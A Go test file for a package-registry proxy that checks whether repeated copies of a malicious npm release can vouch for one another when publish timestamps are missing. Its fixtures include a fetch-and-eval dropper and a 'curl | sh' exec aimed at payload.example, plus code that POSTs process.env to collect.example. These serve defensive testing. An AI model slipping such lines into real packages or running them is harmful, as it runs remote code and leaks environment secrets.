package proxy

import (
	"fmt"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

// profiles are the policy profiles the tests in this file run under.
var profiles = []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict}

// repeatedPayloads are copied into several releases in a row by the tests in
// this file. The droppers hold no capability that calls for continuity
// checks, so a copy of unknown age is admitted as a baseline only if it gets
// the fast lane against its continuity anchor. The exfiltration payload reads
// the environment and sends it out, so a copy must show zero escalation
// against its anchor instead, and the policy engine quarantines it outright
// under either profile.
var repeatedPayloads = []struct {
	name        string
	src         string // index.js, formatted with the patch number
	quarantined bool   // quarantined under every profile
}{
	{"fetch-then-eval", `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`, false},
	{"curl-pipe-sh", `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh"); module.exports = (x) => x + %d;`, false},
	{"env-exfil", `fetch("https://collect.example/v%d", { method: "POST", body: JSON.stringify(process.env) });`, true},
}

const cleanSrc = "module.exports = (x) => x + 1;\n"

// newTestStore returns an empty store in a temporary directory.
func newTestStore(t *testing.T) *store.Store {
	t.Helper()
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	return st
}

// decide requests pkg@version from a new proxy over st that judges with prof
// and, when allowMissing is set, allows missing publish timestamps. It
// returns the decision and the version the request was judged against, ""
// when it had no baseline.
func decide(t *testing.T, upstream string, st *store.Store, prof policy.Profile, allowMissing bool, pkg, version string) (string, string) {
	t.Helper()
	opts, err := policy.OptionsForProfile(prof)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:                   upstream,
		Store:                         st,
		Engine:                        policy.NewEngine(opts),
		FailMode:                      FailClosed,
		AllowPrivateUpstream:          true,
		AllowMissingPublishTimestamps: allowMissing,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	decision := requestDecision(t, ts.URL, pkg, version)
	events, err := st.QueryAudit(1)
	if err != nil || len(events) != 1 || events[0].NewVersion != version {
		t.Fatalf("%s: audit: %v (%+v)", prof, err, events)
	}
	return decision, events[0].PrevVersion
}

// seedCurrentAdmission stores pkg@version as this version of capgate leaves a
// release it admitted: its fingerprint and an ADMITTED record under the
// current trust rules.
func seedCurrentAdmission(t *testing.T, st *store.Store, pkg, version string, tv timedVersion, baselineSource string) {
	t.Helper()
	seedAdmissionUnderRules(t, st, pkg, version, tv, baselineSource, trustRules)
}

// seedAdmissionUnderRules stores pkg@version as a version of capgate that
// applies trust rules revision rules leaves a release it admitted.
func seedAdmissionUnderRules(t *testing.T, st *store.Store, pkg, version string, tv timedVersion, baselineSource string, rules int) {
	t.Helper()
	seedAdmitted(t, st, pkg, version, tv, baselineSource)
	rec, err := st.GetDecision(pkg, version)
	if err != nil || rec == nil {
		t.Fatalf("%s@%s: %v", pkg, version, err)
	}
	rec.TrustRules = rules
	if err := st.PutDecision(*rec); err != nil {
		t.Fatal(err)
	}
}

// stateOf returns the trust state recorded for pkg@version, "" if none.
func stateOf(t *testing.T, st *store.Store, pkg, version string) model.TrustState {
	t.Helper()
	rec, err := st.GetDecision(pkg, version)
	if err != nil || rec == nil {
		return ""
	}
	return rec.State
}

// TestRepeatedPublishWithoutTimestamps covers issue #44. With missing publish
// timestamps allowed and a registry that sends no time map, the continuity
// anchor of a release is the next older release. A payload published three
// times in a row after a clean 1.0.0 used to vouch for itself: 1.0.2 passed
// against 1.0.1, so 1.0.3 rode the zero-delta fast lane against 1.0.2, and a
// fourth copy got through the same way. An anchor whose age cannot be shown
// must now be a trusted baseline itself, so the copies, which nobody approved,
// seeded or admitted, cannot vouch for one another. The last copy must get the
// verdict the first copy gets on its own and the verdict the registry's
// publish times would have given it, on a cold cache, on one where the clean
// 1.0.0 was installed first, and when it is asked for again.
func TestRepeatedPublishWithoutTimestamps(t *testing.T) {
	now := time.Now()
	for _, p := range repeatedPayloads {
		for _, copies := range []int{3, 4} {
			t.Run(fmt.Sprintf("%s/%d copies", p.name, copies), func(t *testing.T) {
				pkg := fmt.Sprintf("no-time-%s-%d", p.name, copies)
				clean := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": cleanSrc})
				untimed := map[string]timedVersion{"1.0.0": {tgz: clean}}
				timed := map[string]timedVersion{"1.0.0": {tgz: clean, publishedAt: now.Add(-30 * 24 * time.Hour)}}
				latest := ""
				for patch := 1; patch <= copies; patch++ {
					latest = fmt.Sprintf("1.0.%d", patch)
					tgz := buildTestTarball(t, pkg, latest, nil, map[string]string{"index.js": fmt.Sprintf(p.src, patch)})
					untimed[latest] = timedVersion{tgz: tgz}
					timed[latest] = timedVersion{tgz: tgz, publishedAt: now.Add(time.Duration(patch-copies-1) * time.Minute)}
				}
				noTimes := newTimedRegistry(t, pkg, latest, untimed)
				withTimes := newTimedRegistry(t, pkg, latest, timed)

				for _, prof := range profiles {
					want, _ := decide(t, withTimes.URL, newTestStore(t), prof, false, pkg, latest)
					if first, _ := decide(t, noTimes.URL, newTestStore(t), prof, true, pkg, "1.0.1"); first != want {
						t.Fatalf("%s: the first copy on its own got %s, the last with publish times %s; the case does not test anything", prof, first, want)
					}
					if want == string(model.DecisionAllowFastLane) || (p.quarantined && want != string(model.DecisionQuarantine)) {
						t.Fatalf("%s: the last copy got %s with publish times", prof, want)
					}

					got, prev := decide(t, noTimes.URL, newTestStore(t), prof, true, pkg, latest)
					if got != want || prev != "" {
						t.Fatalf("%s, cold cache: %s got %s against %q, want %s without a baseline", prof, latest, got, prev, want)
					}

					st := newTestStore(t)
					if got, _ := decide(t, noTimes.URL, st, prof, true, pkg, "1.0.0"); got != string(model.DecisionAllowFastLane) {
						t.Fatalf("%s: installing the clean 1.0.0 got %s", prof, got)
					}
					for _, when := range []string{"after 1.0.0 was installed", "asked for again"} {
						got, prev := decide(t, noTimes.URL, st, prof, true, pkg, latest)
						if got != want || prev != "1.0.0" {
							t.Fatalf("%s, %s: %s got %s against %q, want %s against 1.0.0", prof, when, latest, got, prev, want)
						}
					}
					for patch := 1; patch < copies; patch++ {
						if state := stateOf(t, st, pkg, fmt.Sprintf("1.0.%d", patch)); state.IsTrustedBaseline() {
							t.Fatalf("%s: copy 1.0.%d was recorded as %s", prof, patch, state)
						}
					}
				}
			})
		}
	}
}

// TestTrustedReleaseRootsAChainWithoutTimestamps checks what may still vouch
// when a registry sends no publish times: a chain of releases whose oldest
// link is a trusted baseline, because the operator approved its SHA-512,
// seeded it from a lockfile, or capgate admitted it before. The package is a
// network library, whose releases are checked for the fast lane against their
// anchor, or an SDK that also reads the environment, whose releases are
// checked for zero escalation; every release has the same capabilities. With
// a trusted 1.0.0, 1.0.1 passes against 1.0.0 and 1.0.2 against 1.0.1, so
// 1.0.3 gets the fast lane against 1.0.2. With no trusted release the chain
// vouches for nothing, and 1.0.3 is judged without a baseline.
func TestTrustedReleaseRootsAChainWithoutTimestamps(t *testing.T) {
	kinds := []struct{ name, src string }{
		{"network library", `const https = require("https"); module.exports = (u) => https.get(u + "%d");`},
		{"sdk", `const https = require("https"); const proxy = process.env.HTTPS_PROXY; module.exports = (u) => https.get(u + "%d", { proxy });`},
	}
	roots := []struct {
		name string
		seed func(t *testing.T, st *store.Store, pkg string, v100 timedVersion)
	}{
		{"approved", func(t *testing.T, st *store.Store, pkg string, v100 timedVersion) {
			if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(v100.tgz), ApprovedBy: "secops", ApprovedAt: time.Now()}); err != nil {
				t.Fatal(err)
			}
		}},
		{"lockfile seed", func(t *testing.T, st *store.Store, pkg string, v100 timedVersion) {
			if err := st.PutDecision(model.DecisionRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(v100.tgz), State: model.TrustAdmitted, BaselineSource: "lockfile_seed", Reason: "seeded from package-lock.json (TOFU)"}); err != nil {
				t.Fatal(err)
			}
		}},
		{"admitted before", func(t *testing.T, st *store.Store, pkg string, v100 timedVersion) {
			seedCurrentAdmission(t, st, pkg, "1.0.0", v100, "aged_anchor_verified")
		}},
		{"none", nil},
	}
	for k, kind := range kinds {
		for r, root := range roots {
			t.Run(kind.name+"/"+root.name, func(t *testing.T) {
				pkg := fmt.Sprintf("rooted-%d-%d", k, r)
				versions := map[string]timedVersion{}
				for patch := 0; patch <= 3; patch++ {
					ver := fmt.Sprintf("1.0.%d", patch)
					versions[ver] = timedVersion{tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(kind.src, patch)})}
				}
				reg := newTimedRegistry(t, pkg, "1.0.3", versions)
				for _, prof := range profiles {
					st := newTestStore(t)
					if root.seed == nil {
						got, prev := decide(t, reg.URL, st, prof, true, pkg, "1.0.3")
						if got == string(model.DecisionAllowFastLane) || prev != "" {
							t.Fatalf("%s: 1.0.3 got %s against %q; releases nobody trusted must not vouch for it", prof, got, prev)
						}
						for _, ver := range []string{"1.0.0", "1.0.1", "1.0.2"} {
							if state := stateOf(t, st, pkg, ver); state.IsTrustedBaseline() {
								t.Fatalf("%s: %s was recorded as %s", prof, ver, state)
							}
						}
						continue
					}
					root.seed(t, st, pkg, versions["1.0.0"])
					if got, prev := decide(t, reg.URL, st, prof, true, pkg, "1.0.3"); got != string(model.DecisionAllowFastLane) || prev != "1.0.2" {
						t.Fatalf("%s: 1.0.3 got %s against %q, want ALLOW_FAST_LANE against 1.0.2", prof, got, prev)
					}
					for _, ver := range []string{"1.0.1", "1.0.2"} {
						if state := stateOf(t, st, pkg, ver); state != model.TrustAdmitted {
							t.Fatalf("%s: %s was recorded as %q, want ADMITTED through the chain to 1.0.0", prof, ver, state)
						}
					}
				}
			})
		}
	}
}

// TestWalkLimitWithoutTimestamps covers chains near the predecessor walk's
// limit of four releases when a registry sends no publish times. Checking
// whether a release's anchor is trusted counts against the limit like any
// other release the walk checks. A trusted release fourth in line still roots
// the chain. One fifth in line is past the limit, so no release in between is
// admitted, and the request is judged against that release itself, which the
// fallback to stored trusted baselines finds. Five copies of a payload after
// a clean 1.0.0 cannot get through on the limit either: they are judged
// against 1.0.0 when it was installed before and without a baseline when not.
func TestWalkLimitWithoutTimestamps(t *testing.T) {
	network := `const https = require("https"); module.exports = (u) => https.get(u + "%d");`
	dropper := repeatedPayloads[0].src
	build := func(t *testing.T, pkg string, last int, src func(patch int) string) map[string]timedVersion {
		versions := map[string]timedVersion{}
		for patch := 0; patch <= last; patch++ {
			ver := fmt.Sprintf("1.0.%d", patch)
			versions[ver] = timedVersion{tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": src(patch)})}
		}
		return versions
	}

	t.Run("trusted release fourth in line", func(t *testing.T) {
		pkg := "walk-limit-root-4"
		versions := build(t, pkg, 4, func(p int) string { return fmt.Sprintf(network, p) })
		reg := newTimedRegistry(t, pkg, "1.0.4", versions)
		for _, prof := range profiles {
			st := newTestStore(t)
			seedCurrentAdmission(t, st, pkg, "1.0.0", versions["1.0.0"], "aged_anchor_verified")
			if got, prev := decide(t, reg.URL, st, prof, true, pkg, "1.0.4"); got != string(model.DecisionAllowFastLane) || prev != "1.0.3" {
				t.Fatalf("%s: 1.0.4 got %s against %q, want ALLOW_FAST_LANE against 1.0.3", prof, got, prev)
			}
		}
	})

	t.Run("trusted release fifth in line", func(t *testing.T) {
		pkg := "walk-limit-root-5"
		versions := build(t, pkg, 5, func(p int) string { return fmt.Sprintf(network, p) })
		reg := newTimedRegistry(t, pkg, "1.0.5", versions)
		for _, prof := range profiles {
			st := newTestStore(t)
			seedCurrentAdmission(t, st, pkg, "1.0.0", versions["1.0.0"], "aged_anchor_verified")
			if got, prev := decide(t, reg.URL, st, prof, true, pkg, "1.0.5"); got != string(model.DecisionAllowFastLane) || prev != "1.0.0" {
				t.Fatalf("%s: 1.0.5 got %s against %q, want ALLOW_FAST_LANE against 1.0.0 through the fallback", prof, got, prev)
			}
			for patch := 1; patch <= 4; patch++ {
				if state := stateOf(t, st, pkg, fmt.Sprintf("1.0.%d", patch)); state.IsTrustedBaseline() {
					t.Fatalf("%s: 1.0.%d was recorded as %s, though its chain was not followed to 1.0.0", prof, patch, state)
				}
			}
		}
	})

	t.Run("five copies of a payload", func(t *testing.T) {
		pkg := "walk-limit-copies"
		versions := build(t, pkg, 5, func(p int) string {
			if p == 0 {
				return cleanSrc
			}
			return fmt.Sprintf(dropper, p)
		})
		reg := newTimedRegistry(t, pkg, "1.0.5", versions)
		for _, prof := range profiles {
			want, _ := decide(t, reg.URL, newTestStore(t), prof, true, pkg, "1.0.1")
			if got, prev := decide(t, reg.URL, newTestStore(t), prof, true, pkg, "1.0.5"); got != want || prev != "" {
				t.Fatalf("%s, cold cache: 1.0.5 got %s against %q, want %s without a baseline", prof, got, prev, want)
			}
			st := newTestStore(t)
			if got, _ := decide(t, reg.URL, st, prof, true, pkg, "1.0.0"); got != string(model.DecisionAllowFastLane) {
				t.Fatalf("%s: installing the clean 1.0.0 got %s", prof, got)
			}
			if got, prev := decide(t, reg.URL, st, prof, true, pkg, "1.0.5"); got != want || prev != "1.0.0" {
				t.Fatalf("%s, after 1.0.0 was installed: 1.0.5 got %s against %q, want %s against 1.0.0", prof, got, prev, want)
			}
		}
	})
}

// TestSomeReleasesWithoutPublishTimes covers a registry that sends publish
// times for some releases and not for others. An anchor whose own publish
// time shows that it has been public for 72h vouches without being trusted,
// as it does when every release has a time. Any other anchor of a release
// without a time, including one whose time shows it is younger than 72h, must
// be a trusted baseline, so copies of a payload cannot vouch for one another
// by leaving some of them without a time.
func TestSomeReleasesWithoutPublishTimes(t *testing.T) {
	now := time.Now()
	aged := now.Add(-30 * 24 * time.Hour)
	young := now.Add(-10 * time.Minute)
	sdk := `const https = require("https"); const proxy = process.env.HTTPS_PROXY; module.exports = (u) => https.get(u + "%d", { proxy });`
	dropper := repeatedPayloads[0].src

	cases := []struct {
		name     string
		src      map[string]string    // index.js per version, formatted with the patch number
		times    map[string]time.Time // zero leaves the version out of the time map
		request  string
		fastLane bool   // the request gets the fast lane; otherwise it gets the verdict 1.0.1 gets on its own
		wantPrev string // the version the request is judged against
	}{
		{
			name:     "copies without times after an aged release",
			src:      map[string]string{"1.0.0": cleanSrc, "1.0.1": dropper, "1.0.2": dropper, "1.0.3": dropper},
			times:    map[string]time.Time{"1.0.0": aged},
			request:  "1.0.3",
			wantPrev: "1.0.0",
		},
		{
			name:     "a copy without a time after a young one with a time",
			src:      map[string]string{"1.0.0": cleanSrc, "1.0.1": dropper, "1.0.2": dropper, "1.0.3": dropper},
			times:    map[string]time.Time{"1.0.0": aged, "1.0.1": young},
			request:  "1.0.3",
			wantPrev: "1.0.0",
		},
		{
			name:     "young copies with times after a release without one",
			src:      map[string]string{"1.0.0": cleanSrc, "1.0.1": dropper, "1.0.2": dropper, "1.0.3": dropper},
			times:    map[string]time.Time{"1.0.1": young.Add(-2 * time.Minute), "1.0.2": young.Add(-time.Minute), "1.0.3": young},
			request:  "1.0.3",
			wantPrev: "",
		},
		{
			// The SDK reads the environment, so 1.0.0, which has no older
			// release to be verified against, is not a trusted baseline: only
			// its publish time lets it vouch for 1.0.1.
			name:     "a release without a time after an aged one",
			src:      map[string]string{"1.0.0": sdk, "1.0.1": sdk, "1.0.2": sdk},
			times:    map[string]time.Time{"1.0.0": aged, "1.0.2": young},
			request:  "1.0.2",
			fastLane: true,
			wantPrev: "1.0.1",
		},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pkg := fmt.Sprintf("some-times-%d", i)
			versions := map[string]timedVersion{}
			for ver, src := range tc.src {
				patch := int(ver[len(ver)-1] - '0')
				versions[ver] = timedVersion{
					tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(src, patch)}),
					publishedAt: tc.times[ver],
				}
			}
			reg := newTimedRegistry(t, pkg, tc.request, versions)
			for _, prof := range profiles {
				want := string(model.DecisionAllowFastLane)
				if !tc.fastLane {
					if want, _ = decide(t, reg.URL, newTestStore(t), prof, true, pkg, "1.0.1"); want == string(model.DecisionAllowFastLane) {
						t.Fatalf("%s: 1.0.1 on its own got the fast lane; the case does not test anything", prof)
					}
				}
				if got, prev := decide(t, reg.URL, newTestStore(t), prof, true, pkg, tc.request); got != want || prev != tc.wantPrev {
					t.Fatalf("%s: %s got %s against %q, want %s against %q", prof, tc.request, got, prev, want, tc.wantPrev)
				}
			}
		})
	}
}

// TestAdmissionsWithoutPublishTimesAreVerifiedAgain starts from a store written
// by a version that applied trust rules revision 1, which let copies of a
// payload without publish times vouch for one another when missing timestamps
// were allowed. With them allowed, such a version admitted 1.0.2 of a package
// whose 1.0.1 to 1.0.4 carry the same dropper, and then 1.0.3 against it.
// After the upgrade those records must not let the next copy through, so
// while missing timestamps are allowed a revision 1 ADMITTED record of a
// release of unknown age is verified again before it serves as a baseline,
// whether the walk reaches it or only the fallback to stored baselines does.
// A release that passes is still used and rewritten under the current rules.
// A release that was judged without a baseline, or against an approved
// release, cannot have been admitted through a copy and keeps its trust as it
// is, as does every revision 1 record with timestamps required, which admits
// the same releases under both revisions.
func TestAdmissionsWithoutPublishTimesAreVerifiedAgain(t *testing.T) {
	network := `const https = require("https"); module.exports = (u) => https.get(u + "%d");`
	dropper := repeatedPayloads[0].src
	series := func(last int, src func(patch int) string) map[string]string {
		m := map[string]string{}
		for patch := 0; patch <= last; patch++ {
			m[fmt.Sprintf("1.0.%d", patch)] = src(patch)
		}
		return m
	}
	copies := func(last int) map[string]string {
		return series(last, func(p int) string {
			if p == 0 {
				return cleanSrc
			}
			return dropper
		})
	}
	library := func(last int) map[string]string { return series(last, func(int) string { return network }) }

	cases := []struct {
		name         string
		src          map[string]string // index.js per version, formatted with the patch number; no version has a publish time
		allowMissing bool
		approved     string            // a version the operator approved, if any
		seeded       map[string]string // version -> baseline source of its revision 1 ADMITTED record
		request      string
		fastLane     bool   // the request gets the fast lane; otherwise what a fresh store decides, which must not be the fast lane
		wantPrev     string // the version the request is judged against
		after        map[string]model.DecisionRecord
	}{
		{
			name:         "copies admitted through the gap",
			src:          copies(4),
			allowMissing: true,
			seeded:       map[string]string{"1.0.2": "standalone_clean", "1.0.3": "standalone_clean"},
			request:      "1.0.4",
			after: map[string]model.DecisionRecord{
				"1.0.2": {State: model.TrustObserved},
				"1.0.3": {State: model.TrustObserved},
			},
		},
		{
			// The walk spends its four checks on 1.0.5 to 1.0.2, so only the
			// fallback reaches 1.0.1; it cannot verify the record, so it
			// passes it over and leaves it as it is.
			name:         "copy admitted through the gap, past the walk",
			src:          copies(6),
			allowMissing: true,
			seeded:       map[string]string{"1.0.1": "aged_anchor_verified"},
			request:      "1.0.6",
			after:        map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted, TrustRules: 1}},
		},
		{
			name:         "release whose chain reaches an approval",
			src:          library(2),
			allowMissing: true,
			approved:     "1.0.0",
			seeded:       map[string]string{"1.0.1": "standalone_clean"},
			request:      "1.0.2",
			fastLane:     true,
			wantPrev:     "1.0.1",
			after:        map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted, TrustRules: trustRules}},
		},
		{
			name:         "release judged without a baseline",
			src:          library(3),
			allowMissing: true,
			seeded:       map[string]string{"1.0.0": "none"},
			request:      "1.0.3",
			fastLane:     true,
			wantPrev:     "1.0.2",
			after: map[string]model.DecisionRecord{
				"1.0.0": {State: model.TrustAdmitted, TrustRules: 1},
				"1.0.1": {State: model.TrustAdmitted, TrustRules: trustRules},
				"1.0.2": {State: model.TrustAdmitted, TrustRules: trustRules},
			},
		},
		{
			name:         "release judged against an approved one",
			src:          library(2),
			allowMissing: true,
			approved:     "1.0.0",
			seeded:       map[string]string{"1.0.1": "cached_approved"},
			request:      "1.0.2",
			fastLane:     true,
			wantPrev:     "1.0.1",
			after:        map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted, TrustRules: 1}},
		},
		{
			name:     "timestamps required",
			src:      library(2),
			seeded:   map[string]string{"1.0.1": "standalone_clean"},
			request:  "1.0.2",
			fastLane: true,
			wantPrev: "1.0.1",
			after:    map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted, TrustRules: 1}},
		},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pkg := fmt.Sprintf("revision-1-%d", i)
			versions := map[string]timedVersion{}
			for ver, src := range tc.src {
				patch := int(ver[len(ver)-1] - '0')
				versions[ver] = timedVersion{tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(src, patch)})}
			}
			reg := newTimedRegistry(t, pkg, tc.request, versions)
			approve := func(st *store.Store) {
				if tc.approved == "" {
					return
				}
				if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: tc.approved, SHA512: store.SHA512Hex(versions[tc.approved].tgz), ApprovedBy: "secops", ApprovedAt: time.Now()}); err != nil {
					t.Fatal(err)
				}
			}
			for _, prof := range profiles {
				want := string(model.DecisionAllowFastLane)
				if !tc.fastLane {
					fresh := newTestStore(t)
					approve(fresh)
					if want, _ = decide(t, reg.URL, fresh, prof, tc.allowMissing, pkg, tc.request); want == string(model.DecisionAllowFastLane) {
						t.Fatalf("%s: a fresh store fast-laned %s; the case does not test anything", prof, tc.request)
					}
				}
				st := newTestStore(t)
				approve(st)
				for ver, src := range tc.seeded {
					seedAdmissionUnderRules(t, st, pkg, ver, versions[ver], src, 1)
				}
				if got, prev := decide(t, reg.URL, st, prof, tc.allowMissing, pkg, tc.request); got != want || prev != tc.wantPrev {
					t.Fatalf("%s: %s over the revision 1 records got %s against %q, want %s against %q", prof, tc.request, got, prev, want, tc.wantPrev)
				}
				for ver, want := range tc.after {
					rec, err := st.GetDecision(pkg, ver)
					if err != nil || rec == nil || rec.State != want.State || rec.TrustRules != want.TrustRules {
						t.Fatalf("%s: %s record %+v (err %v), want state %s with trust rules %d", prof, ver, rec, err, want.State, want.TrustRules)
					}
				}
			}
		})
	}
}

// TestMalwareReleaseDoesNotRootAChainWithoutTimestamps covers a trusted root
// with a malware advisory, which OSV reports or which is on record while OSV
// is turned off. The approval on 1.0.0 does not lift the advisory, so 1.0.0
// must not vouch for 1.0.1 and, through it, for 1.0.2. 1.0.3 is judged
// without a baseline, and 1.0.0 stays quarantined with the advisory on
// record.
func TestMalwareReleaseDoesNotRootAChainWithoutTimestamps(t *testing.T) {
	pkg := "flagged-root"
	network := `const https = require("https"); module.exports = (u) => https.get(u + "%d");`
	versions := map[string]timedVersion{}
	for patch := 0; patch <= 3; patch++ {
		ver := fmt.Sprintf("1.0.%d", patch)
		versions[ver] = timedVersion{tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(network, patch)})}
	}
	reg := newTimedRegistry(t, pkg, "1.0.3", versions)
	approve := func(t *testing.T, st *store.Store) {
		t.Helper()
		if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(versions["1.0.0"].tgz), ApprovedBy: "secops", ApprovedAt: time.Now()}); err != nil {
			t.Fatal(err)
		}
	}
	check := func(t *testing.T, prof policy.Profile, st *store.Store, got string) {
		t.Helper()
		if got == string(model.DecisionAllowFastLane) {
			t.Fatalf("%s: 1.0.3 got the fast lane through a chain rooted on a release with a malware advisory", prof)
		}
		events, err := st.QueryAudit(1)
		if err != nil || len(events) != 1 || events[0].NewVersion != "1.0.3" || events[0].PrevVersion != "" {
			t.Fatalf("%s: audit: %v (%+v), want 1.0.3 judged without a baseline", prof, err, events)
		}
		rec, err := st.GetDecision(pkg, "1.0.0")
		if err != nil || rec == nil || rec.State != model.TrustQuarantined || !rec.HasMalwareAdvisory() {
			t.Fatalf("%s: 1.0.0 record %+v (err %v), want it quarantined with the advisory", prof, rec, err)
		}
		for _, ver := range []string{"1.0.1", "1.0.2"} {
			if state := stateOf(t, st, pkg, ver); state.IsTrustedBaseline() {
				t.Fatalf("%s: %s was recorded as %s", prof, ver, state)
			}
		}
	}

	t.Run("reported by OSV", func(t *testing.T) {
		osvSrv := newFakeOSV(t)
		osvSrv.flag(pkg, "1.0.0")
		for _, prof := range profiles {
			_, st, ts := newOSVTestProxy(t, reg.URL, prof, osvSrv.newClient(), func(c *Config) { c.AllowMissingPublishTimestamps = true })
			approve(t, st)
			check(t, prof, st, requestDecision(t, ts.URL, pkg, "1.0.3"))
		}
	})

	t.Run("on record with OSV off", func(t *testing.T) {
		for _, prof := range profiles {
			st := newTestStore(t)
			approve(t, st)
			if err := st.PutDecisionAfterOSVAnswer(model.DecisionRecord{
				Package:           pkg,
				Version:           "1.0.0",
				SHA512:            store.SHA512Hex(versions["1.0.0"].tgz),
				State:             model.TrustQuarantined,
				Quarantined:       true,
				Reason:            predecessorRejectedPrefix + malwareAdvisoryReason + " " + testMalwareID,
				MalwareAdvisories: []string{testMalwareID},
			}); err != nil {
				t.Fatal(err)
			}
			got, _ := decide(t, reg.URL, st, prof, true, pkg, "1.0.3")
			check(t, prof, st, got)
		}
	})
}
